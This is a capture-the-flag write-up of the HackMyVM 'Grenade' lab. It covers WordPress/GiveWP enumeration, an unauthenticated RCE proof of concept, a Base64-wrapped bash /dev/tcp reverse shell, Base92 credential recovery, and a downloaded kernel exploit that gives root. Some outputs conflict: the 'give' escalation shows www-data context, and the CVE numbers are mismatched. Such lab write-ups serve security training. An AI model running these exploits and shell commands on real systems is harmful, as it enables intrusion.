---
title: "HackMyVM - Grenade Writeup"
date: 2026-12-24T18:14:46+05:30
description: "HackMyVM Grenade writeup covering GiveWP remote code execution, credential recovery, and Linux kernel privilege escalation."
summary: "Exploited an unauthenticated RCE vulnerability in the GiveWP WordPress plugin to gain a www-data reverse shell. Recovered the give user's credentials from a Base92-encoded backup file and leveraged the Linux Copy Fail kernel vulnerability to escalate privileges to root."
platform: "hackmyvm"
difficulty: "medium"
os: "Linux"
status: "active"
featured: true
featured_image: "/images/writeups/hackmyvm/Grenade.png"
tags: ["linux", "nmap", "wordpress", "givewp", "php", "unauthenticated-rce", "object-injection", "reverse-shell", "credential-disclosure", "base92", "ssh", "kernel-exploit", "copy-fail", "cve-2026-31431", "privilege-escalation", "root"]
skills: ["Network Discovery", "Nmap", "WordPress Enumeration", "Plugin Vulnerability Analysis", "Remote Code Execution", "Reverse Shell", "Linux Filesystem Enumeration", "Credential Recovery", "SSH Access", "Kernel Exploitation", "Linux Privilege Escalation"]
comments: false
draft: false
---

## Overview

<img width="842" height="438" alt="Grenade" src="/images/writeups/hackmyvm/Grenade.png" />

Grenade is a Linux machine running WordPress with a vulnerable GiveWP donation plugin. Unauthenticated remote code execution provides initial access as `www-data`. A Base92-encoded backup file reveals credentials for the local `give` user, who can exploit the Linux Copy Fail kernel vulnerability to obtain root privileges.

The attack chain moves from WordPress enumeration → GiveWP RCE → www-data reverse shell → Base92 credential recovery → SSH as give → Copy Fail kernel exploit → root.

### Key Vulnerabilities

- Unauthenticated `remote code execution` in the `GiveWP` plugin via `CVE-2026-82222`, as identified in the lab.
- Sensitive user credentials stored in an accessible `Base92-encoded` backup file.
- Linux kernel local privilege escalation via `CVE-2026-31431` (`Copy Fail`).
- Insecure credential storage and vulnerable software components enable chained privilege escalation.

## 🔎 Enumeration

### Network Discovery

First, scan the local network to identify active hosts using `arp-scan`.

```bash
sudo arp-scan --localnet
```

**output:**

```text
$ sudo arp-scan  --localnet          
[sudo] password for arc: 
Interface: eth0, type: EN10MB, MAC: 00:0c:29:8d:a8:e2, IPv4: 192.168.29.56
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
192.168.29.1    ac:10:07:a3:0a:57       (Unknown)
192.168.29.20   a8:6b:ad:0e:59:97       Hon Hai Precision Ind. Co.,Ltd.
192.168.29.48   08:00:27:a6:21:1e       PCS Systemtechnik GmbH
192.168.29.67   da:66:f6:a0:42:e1       (Unknown: locally administered)

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 2.106 seconds (121.56 hosts/sec). 4 responded
```

The target machine was identified at `192.168.29.48`.

### Port Scanning

Scan the target using Nmap to identify open ports and running services.

```bash
nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.48
```

**Results:**

```text
$ nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.48
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-24 01:08 -0800
Nmap scan report for 192.168.29.48
Host is up (0.0025s latency).
Not shown: 65501 filtered tcp ports (no-response), 32 filtered tcp ports (admin-prohibited)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.9 (protocol 2.0)
| ssh-hostkey: 
|   256 28:cd:12:0f:cc:7f:13:4f:1b:dc:95:e7:69:d0:a2:93 (ECDSA)
|_  256 61:54:06:fb:4b:d6:38:ea:91:a3:06:df:f8:1f:d4:ed (ED25519)
8080/tcp open  http    Apache httpd 2.4.63 ((AlmaLinux))
|_http-generator: WordPress 6.6.2
|_http-server-header: Apache/2.4.63 (AlmaLinux)
|_http-title: Grenade Lab
|_http-open-proxy: Proxy might be redirecting requests
MAC Address: 08:00:27:A6:21:1E (Oracle VirtualBox virtual NIC)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 42.89 seconds
```

The target exposes two services:

- `Port 22`: SSH
- `Port 8080`: Apache HTTP Server hosting WordPress

### HTTP Header Analysis

Check the HTTP response headers.

```bash
curl -I http://192.168.29.48:8080
```

**Output:**

```http
$ curl -I 192.168.29.48:8080
HTTP/1.1 200 OK
Date: Thu, 24 Dec 2026 09:17:18 GMT
Server: Apache/2.4.63 (AlmaLinux)
X-Powered-By: PHP/8.1.34
Link: <http://grenade.hmv:8080/index.php?rest_route=/>; rel="https://api.w.org/"
Content-Type: text/html; charset=UTF-8
```

The response reveals the hostname `grenade.hmv`.

Add the hostname to the local hosts file.

```bash
echo -e '192.168.29.48    grenade.hmv' | sudo tee -a /etc/hosts
```

Open the application: `http://grenade.hmv:8080`

<img width="1918" height="938" alt="image" src="https://github.com/user-attachments/assets/ddd6853b-6de2-4dae-bad1-e2f1aad88be0" />

The website displays a landing page titled `Grenade Lab`, with the tagline:

> A commitment to innovation and sustainability.

### Directory Enumeration

Enumerate directories and files using Gobuster.

```bash
gobuster dir -u http://grenade.hmv:8080/ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
```

**Results:**

```text
$ gobuster dir -u http://grenade.hmv:8080/ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt  
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://grenade.hmv:8080/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.hta                 (Status: 403) [Size: 199]
.htpasswd            (Status: 403) [Size: 199]
.htaccess            (Status: 403) [Size: 199]
cgi-bin/             (Status: 403) [Size: 199]
index.php            (Status: 301) [Size: 0] [--> http://grenade.hmv:8080/]
wp-admin             (Status: 301) [Size: 241] [--> http://grenade.hmv:8080/wp-admin/]
wp-content           (Status: 301) [Size: 243] [--> http://grenade.hmv:8080/wp-content/]
wp-includes          (Status: 301) [Size: 244] [--> http://grenade.hmv:8080/wp-includes/]
xmlrpc.php           (Status: 405) [Size: 42]
Progress: 4751 / 4751 (100.00%)
===============================================================
Finished
===============================================================
```

The discovered paths confirm that the application is running WordPress.

### WordPress User Enumeration

Use WPScan to enumerate WordPress users.

```bash
wpscan --url http://grenade.hmv:8080/ --enumerate u
```

**Output:**

```text
$ wpscan --url http://grenade.hmv:8080/ --enumerate u 
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ Â®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

                  WordPress Security Scanner
                         Version 4.1.0
                    An Automattic endeavor
                    https://automattic.com
_______________________________________________________________

[+] URL: http://grenade.hmv:8080/ [192.168.29.48]
[+] Started: Thu Dec 24 01:33:31 2026
[+] Command Line: wpscan --url http://grenade.hmv:8080/ --enumerate u
[+] Hostname: arc

Interesting Finding(s):

[+] Headers
 | Interesting Entries:
 |  - Server: Apache/2.4.63 (AlmaLinux)
 |  - X-Powered-By: PHP/8.1.34
 | Found By: Headers (Passive Detection)
 | Confidence: 100%
......
......
......
[+] WordPress theme in use: twentytwentyfour
 | Location: http://grenade.hmv:8080/wp-content/themes/twentytwentyfour/
 | Last Updated: 2026-08-19 7:00am GMT (4 months ago, per WordPress.org)
 | Active Installs: 500,000 (per WordPress.org)
 | Readme: http://grenade.hmv:8080/wp-content/themes/twentytwentyfour/readme.txt
 | [!] The version is out of date, the latest version is 1.5
 | Style URL: http://grenade.hmv:8080/wp-content/themes/twentytwentyfour/style.css
 | Style Name: Twenty Twenty-Four
 | Style URI: https://wordpress.org/themes/twentytwentyfour/
 | Description: Twenty Twenty-Four is designed to be flexible, versatile and applicable to any website. Its collecti...
 | Author: the WordPress team
 | Author URI: https://wordpress.org
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | Version: 1.2 (80% confidence)
 | Found By: Style (Passive Detection)
 |  - http://grenade.hmv:8080/wp-content/themes/twentytwentyfour/style.css, Match: 'Version: 1.2'

[+] Enumerating Users (via Passive and Aggressive Methods)

[+] lab-admin
 | Found By: Author Posts - Display Name (Passive Detection)
 Brute Forcing Author IDs - Time: 00:00:00 <===============================================================================> (10 / 10) 100.00% Time: 00:00:00
[i] 1 user(s) Identified.
[!] No WPScan API Token given, as a result vulnerability data has not been output.
[!] You can get a free API token with 25 daily requests by registering at https://wpscan.com/register
[+] Finished: Thu Dec 24 01:33:36 2026
[+] Requests Done: 53
[+] Cached Requests: 6
[+] Most response codes received: 404: 29, 200: 21, 403: 2, 302: 1
[+] Data Sent: 13.465 KB
[+] Data Received: 401.069 KB
[+] Memory used: 210.27 MB
[+] Elapsed time: 00:00:04
```

The scan identifies a WordPress user named `lab-admin`.

### Theme Enumeration

Enumerate the installed WordPress themes.

```bash
wpscan --url http://grenade.hmv:8080/ --enumerate t
```

**Output:**
```
$ wpscan --url http://grenade.hmv:8080/ --enumerate t                           
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ Â®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

                  WordPress Security Scanner
                         Version 4.1.0
                    An Automattic endeavor
                    https://automattic.com
_______________________________________________________________

[+] URL: http://grenade.hmv:8080/ [192.168.29.48]
[+] Started: Thu Dec 24 02:18:47 2026
[+] Command Line: wpscan --url http://grenade.hmv:8080/ --enumerate t
[+] Hostname: arc

Interesting Finding(s):

[+] Headers
 | Interesting Entries:
 |  - Server: Apache/2.4.63 (AlmaLinux)
 |  - X-Powered-By: PHP/8.1.34
 | Found By: Headers (Passive Detection)
 | Confidence: 100%
......
......
......
[+] Enumerating Most Popular Themes (via Passive and Aggressive Methods)

[+] twentytwentyfour
 | Location: http://grenade.hmv:8080/wp-content/themes/twentytwentyfour/
 | Last Updated: 2026-08-19 7:00am GMT (4 months ago, per WordPress.org)
 | Active Installs: 500,000 (per WordPress.org)
 | Readme: http://grenade.hmv:8080/wp-content/themes/twentytwentyfour/readme.txt
 | [!] The version is out of date, the latest version is 1.5
 | Style URL: http://grenade.hmv:8080/wp-content/themes/twentytwentyfour/style.css
 | Style Name: Twenty Twenty-Four
 | Style URI: https://wordpress.org/themes/twentytwentyfour/
 | Description: Twenty Twenty-Four is designed to be flexible, versatile and applicable to any website. Its collecti...
 | Author: the WordPress team
 | Author URI: https://wordpress.org
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | Version: 1.2 (80% confidence)
 | Found By: Style (Passive Detection)
 |  - http://grenade.hmv:8080/wp-content/themes/twentytwentyfour/style.css, Match: 'Version: 1.2'

[+] twentytwentythree
 | Location: http://grenade.hmv:8080/wp-content/themes/twentytwentythree/
 | Last Updated: 2026-08-19 7:00am GMT (4 months ago, per WordPress.org)
 | Active Installs: 200,000 (per WordPress.org)
 | Readme: http://grenade.hmv:8080/wp-content/themes/twentytwentythree/readme.txt
 | [!] The version is out of date, the latest version is 1.6
 | Style URL: http://grenade.hmv:8080/wp-content/themes/twentytwentythree/style.css
 | Style Name: Twenty Twenty-Three
 | Style URI: https://wordpress.org/themes/twentytwentythree
 | Description: Twenty Twenty-Three is designed to take advantage of the new design tools introduced in WordPress 6....
 | Author: the WordPress team
 | Author URI: https://wordpress.org
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://grenade.hmv:8080/wp-content/themes/twentytwentythree/, status: 403
 |
 | Version: 1.5 (80% confidence)
 | Found By: Style (Passive Detection)
 |  - http://grenade.hmv:8080/wp-content/themes/twentytwentythree/style.css, Match: 'Version: 1.5'

[+] twentytwentytwo
 | Location: http://grenade.hmv:8080/wp-content/themes/twentytwentytwo/
 | Last Updated: 2026-08-19 7:00am GMT (4 months ago, per WordPress.org)
 | Active Installs: 100,000 (per WordPress.org)
 | Readme: http://grenade.hmv:8080/wp-content/themes/twentytwentytwo/readme.txt
 | [!] The version is out of date, the latest version is 2.1
 | Style URL: http://grenade.hmv:8080/wp-content/themes/twentytwentytwo/style.css
 | Style Name: Twenty Twenty-Two
 | Style URI: https://wordpress.org/themes/twentytwentytwo/
 | Description: Built on a solidly designed foundation, Twenty Twenty-Two embraces the idea that everyone deserves a...
 | Author: the WordPress team
 | Author URI: https://wordpress.org/
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://grenade.hmv:8080/wp-content/themes/twentytwentytwo/, status: 200
 |
 | Version: 1.8 (80% confidence)
 | Found By: Style (Passive Detection)
 |  - http://grenade.hmv:8080/wp-content/themes/twentytwentytwo/style.css, Match: 'Version: 1.8'
 Checking Known Locations - Time: 00:00:02 <=============================================================================> (399 / 399) 100.00% Time: 00:00:02
[i] 3 theme(s) Identified.
[!] No WPScan API Token given, as a result vulnerability data has not been output.
[!] You can get a free API token with 25 daily requests by registering at https://wpscan.com/register
[+] Finished: Thu Dec 24 02:18:53 2026
[+] Requests Done: 441
[+] Cached Requests: 17
[+] Most response codes received: 404: 410, 200: 25, 403: 5, 302: 1
[+] Data Sent: 120.187 KB
[+] Data Received: 379.222 KB
[+] Memory used: 212.238 MB
[+] Elapsed time: 00:00:05
```
Identified themes:

| Theme | Version |
|---|---|
| Twenty Twenty-Four | `1.2` |
| Twenty Twenty-Three | `1.5` |
| Twenty Twenty-Two | `1.8` |

The scan reports outdated theme versions. However, no specific exploitable theme vulnerability was identified during this enumeration.

### Plugin Enumeration

Enumerate installed WordPress plugins.

```bash
wpscan --url http://grenade.hmv:8080/ --enumerate p
```

**Results:**

```text
$ wpscan --url http://grenade.hmv:8080/ --enumerate p              
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ Â®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

                  WordPress Security Scanner
                         Version 4.1.0
                    An Automattic endeavor
                    https://automattic.com
_______________________________________________________________

[+] URL: http://grenade.hmv:8080/ [192.168.29.48]
[+] Started: Thu Dec 24 02:30:24 2026
[+] Command Line: wpscan --url http://grenade.hmv:8080/ --enumerate p
[+] Hostname: arc

Interesting Finding(s):

[+] Headers
 | Interesting Entries:
 |  - Server: Apache/2.4.63 (AlmaLinux)
 |  - X-Powered-By: PHP/8.1.34
 | Found By: Headers (Passive Detection)
 | Confidence: 100%
.......
.......
.......
[+] Enumerating Most Popular Plugins (via Passive and Aggressive Methods)

[+] give
 | Location: http://grenade.hmv:8080/wp-content/plugins/give/
 | Last Updated: 2026-12-21 6:56pm GMT (2 days ago, per WordPress.org)
 | Active Installs: 100,000 (per WordPress.org)
 | Readme: http://grenade.hmv:8080/wp-content/plugins/give/readme.txt
 | [!] The version is out of date, the latest version is 4.21.1.1
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | Version: 4.16.5.1 (100% confidence)
 | Found By: Meta Tag (Passive Detection)
 |  - http://grenade.hmv:8080/, Match: 'Give v4.16.5.1'
 | Confirmed By: Javascript Var (Passive Detection)
 |  - http://grenade.hmv:8080/, Match: '"1","give_version":"4.16.5.1","magnific_options"'

[+] akismet
 | Location: http://grenade.hmv:8080/wp-content/plugins/akismet/
 | Latest Version: 5.7.2
 | Last Updated: 2026-12-08 11:33am GMT (15 days ago, per WordPress.org)
 | Active Installs: 5,000,000 (per WordPress.org)
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://grenade.hmv:8080/wp-content/plugins/akismet/, status: 403
 |
 | The version could not be determined.
 Checking Known Locations - Time: 00:00:02 <===========================================================================> (1499 / 1499) 100.00% Time: 00:00:02
[i] 2 plugin(s) Identified.
[!] No WPScan API Token given, as a result vulnerability data has not been output.
[!] You can get a free API token with 25 daily requests by registering at https://wpscan.com/register
[+] Finished: Thu Dec 24 02:30:32 2026
[+] Requests Done: 1539
[+] Cached Requests: 8
[+] Most response codes received: 404: 1510, 200: 20, 403: 8, 302: 1
[+] Data Sent: 431.936 KB
[+] Data Received: 668.102 KB
[+] Memory used: 303.961 MB
[+] Elapsed time: 00:00:08
```

The GiveWP plugin version `4.16.5.1` becomes the primary focus of further investigation.

## 🐚 Initial Access

### Exploiting GiveWP – CVE-2026-82222

During further research, a potential `unauthenticated Remote Code Execution` vulnerability was identified in `GiveWP`.

The vulnerability referenced in the lab is `CVE-2026-82222`, described in the supplied exploit research as an unauthenticated `PHP Object` Injection vulnerability affecting `GiveWP` versions up to `4.16.7.1`.

The reported exploitation chain involves injecting serialized PHP objects through legacy donation functionality and triggering command execution.

A proof of concept was located on GitHub.

**Download the exploit:**

```bash
wget https://raw.githubusercontent.com/dinosn/givewp-cve-2026-82222-rce-lab/refs/heads/main/CVE-2026-8222-RCE.py
```

After reviewing the exploit source code, the `--cmd` argument was identified as the option used to execute system commands.

### Confirming Remote Code Execution

Execute basic commands to verify whether the vulnerability is exploitable.

```bash
python3 CVE-2026-8222-RCE.py -u http://grenade.hmv:8080/ --cmd 'id;whoami;hostname'
```

**Output:**

```text
$ python3 CVE-2026-8222-RCE.py -u http://grenade.hmv:8080/ --cmd 'id;whoami;hostname'
CVE-2026-82222 GiveWP unauth RCE PoC â€” 1 target(s), cmd='id;whoami;hostname'

[*] target http://grenade.hmv:8080  token adwog7l6cdka
    [PASS] register (auth cookie issued) â€” status=200
    [PASS] profile nonce harvested â€” uid='22'
    [PASS] gadget stored in last_name meta â€” update=True stored_len=497
    [PASS] donation form discovered â€” form_id=4 via http://grenade.hmv:8080/?give_forms=donate-now
    [PASS] donation nonce via admin-ajax â€” nonce=4a78dad8d3...
    [PASS] session poisoned (HTTP 500 after write) â€” status=500
    [PASS] command executed (marker fetched over HTTP) â€” trigger#1
    ---- command output ----------------------------------
    uid=993(www-data) gid=993(www-data) groups=993(www-data) context=system_u:system_r:httpd_t:s0
    www-data
    grenade
    ----------------------------------------------------

================================================================
target                                     result      
----------------------------------------------------------------
http://grenade.hmv:8080/                   RCE CONFIRMED
================================================================
1/1 target(s) confirmed command execution
```

The command execution is confirmed, and the web application runs with the privileges of `www-data`.

### Obtaining a Reverse Shell

Encode the reverse shell command using Base64.

```bash
echo "bash -i >& /dev/tcp/192.168.29.56/4444 0>&1" | base64
```

**Encoded payload:**

```text
YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjI5LjU2LzQ0NDQgMD4mMQo=
```

Start a listener on port 4444.

```bash
penelope -p 4444
```

Execute the encoded payload through the `RCE` vulnerability.

```bash
python3 CVE-2026-8222-RCE.py -u http://grenade.hmv:8080/ --cmd 'echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjI5LjU2LzQ0NDQgMD4mMQo= | base64 -d|bash'
```

The listener receives a reverse shell.

```text
$ penelope -p 4444
[+] Listening for reverse shells on 0.0.0.0:4444 -> 127.0.0.1 • 192.168.29.56
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => grenade 192.168.29.48 Linux-x86_64 👤 www-data(993) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/arc/.penelope/sessions/grenade~192.168.29.48-Linux-x86_64/2026_12_24-03_27_03-099-www-data(993).log
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
bash-5.2$ id ; whoami ; hostname
uid=993(www-data) gid=993(www-data) groups=993(www-data) context=system_u:system_r:httpd_t:s0
www-data
grenade
bash-5.2$ 
```

We now have shell access to the target as `www-data`.

## 🧑‍💻 Horizontal Privilege Escalation - www-data to give

### Enumerating Local Users

Check the users with interactive shells.

```bash
cat /etc/passwd | grep bash
```

**Output:**

```text
bash-5.2$ cat /etc/passwd | grep bash
root:x:0:0:Super User:/root:/bin/bash
give:x:1001:1001::/home/give:/bin/bash
bash-5.2$
```

The machine contains a user named `give`, in addition to `root`.

### Finding Stored Credentials

During filesystem enumeration, the `/var/backups/` directory was discovered and contains:

```text
bash-5.2$ ls -la /var/backups/
total 8
drwxr-xr-x.  2 root root   23 Sep  3 13:52 .
drwxr-xr-x. 21 root root 4096 Sep  3 13:52 ..
-rw-r--r--.  1 root root   32 Sep  3 13:52 creds.b92
```

The file `creds.b92` appears to contain an encoded credential.

Read the file.

```bash
cat /var/backups/creds.b92
```

**Output:**

```text
bash-5.2$ cat /var/backups/creds.b92 
FC2KVC3.5AIbSPUc:c0fZn*q*!t4A@.
bash-5.2$ 
```

Based on the file extension, the string was suspected to be Base92 encoded.

### Decoding the Credentials

Use the Base92 decoding utility at [dcode.fr](https://www.dcode.fr/base92-encoding).

<img width="1918" height="855" alt="Screenshot_2026-12-24_03_45_16" src="https://github.com/user-attachments/assets/3f8fda18-e490-4ba6-b458-821876374cbf" />

The decoded credential is:

| Username | Password |
|---|---|
| give | asp8r32aFAOhf2alsudf |

The password can now be used to access the local `give` account.

### SSH Access as give

Connect to the target using the recovered credentials.

```bash
ssh give@192.168.29.48
```

Verify the access.

```text
$ ssh give@192.168.29.48
give@192.168.29.48's password: 
Last login: Thu Dec 24 19:46:32 2026 from 192.168.29.56
[give@grenade ~]$ id ; whoami ; hostname
uid=1001(give) gid=1001(give) groups=1001(give) context=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023
give
grenade
[give@grenade ~]$ 
```

We have successfully escalated from `www-data` to the `give` user.

## 👑 Privilege Escalation - Give to Root

### Kernel Enumeration

Check the kernel version.

```bash
uname -a
```

**Output:**

```text
bash-5.2$ uname -a
Linux grenade 6.12.0-124.8.1.el10_1.x86_64 #1 SMP PREEMPT_DYNAMIC Tue Nov 11 11:41:04 EST 2025 x86_64 GNU/Linux
```

The target is running Linux kernel `6.12.0-124.8.1.el10_1.x86_64`.

Further research identified a potential local privilege escalation vulnerability referenced as `CVE-2026-31431`, also known as `Copy Fail`.

The exploit research describes a vulnerability in the Linux `algif_aead` crypto module that can allow a local attacker to corrupt page-cache memory and escalate privileges.

### Escalating from give to root

Download the proof of concept.

```bash
wget https://raw.githubusercontent.com/freelabz/CVE-2026-31431/refs/heads/main/poc.sh
```

Add executable permissions.

```bash
chmod +x poc.sh
```

Execute the exploit.

```bash
./poc.sh
```

The exploit spawns a root shell.

```text
bash-5.2$ ./poc.sh 
[root@grenade tmp]# id ;whoami 
uid=0(root) gid=993(www-data) groups=993(www-data) context=system_u:system_r:httpd_t:s0
root
[root@grenade tmp]# 
```

Although the shell has UID 0, its primary group and SELinux context remain associated with the original web-server process. This output still confirms effective root privileges.

We have successfully escalated from `give` to `root` 🚩.

## 🏁 Flags

### User Flag

```bash
cat /home/give/user.txt
```

```text
[root@grenade root]# cat /home/give/user.txt 
HMV{user-a1ec23e9b9ab43a88222d9**********}
```

### Root Flag

```bash
cat /root/root.txt
```

```text
[root@grenade root]# cat /root/root.txt 
HMV{root-2582609dcdfd475beea5ab5**********}
```

## 🚀 Key Takeaways

- WordPress plugins should be kept updated and regularly audited for vulnerabilities.
- Unauthenticated object injection can become critical when chained with executable gadgets.
- Sensitive credentials should never be stored in easily accessible encoded backup files.
- Encoding is not encryption and should not be used as a substitute for secure credential storage.
- Kernel vulnerabilities can provide local privilege escalation when an attacker already has access to a low-privileged account.
- Root privilege escalation should be assessed alongside SELinux context and group identity.

**Learn → Break → Defend → Repeat**
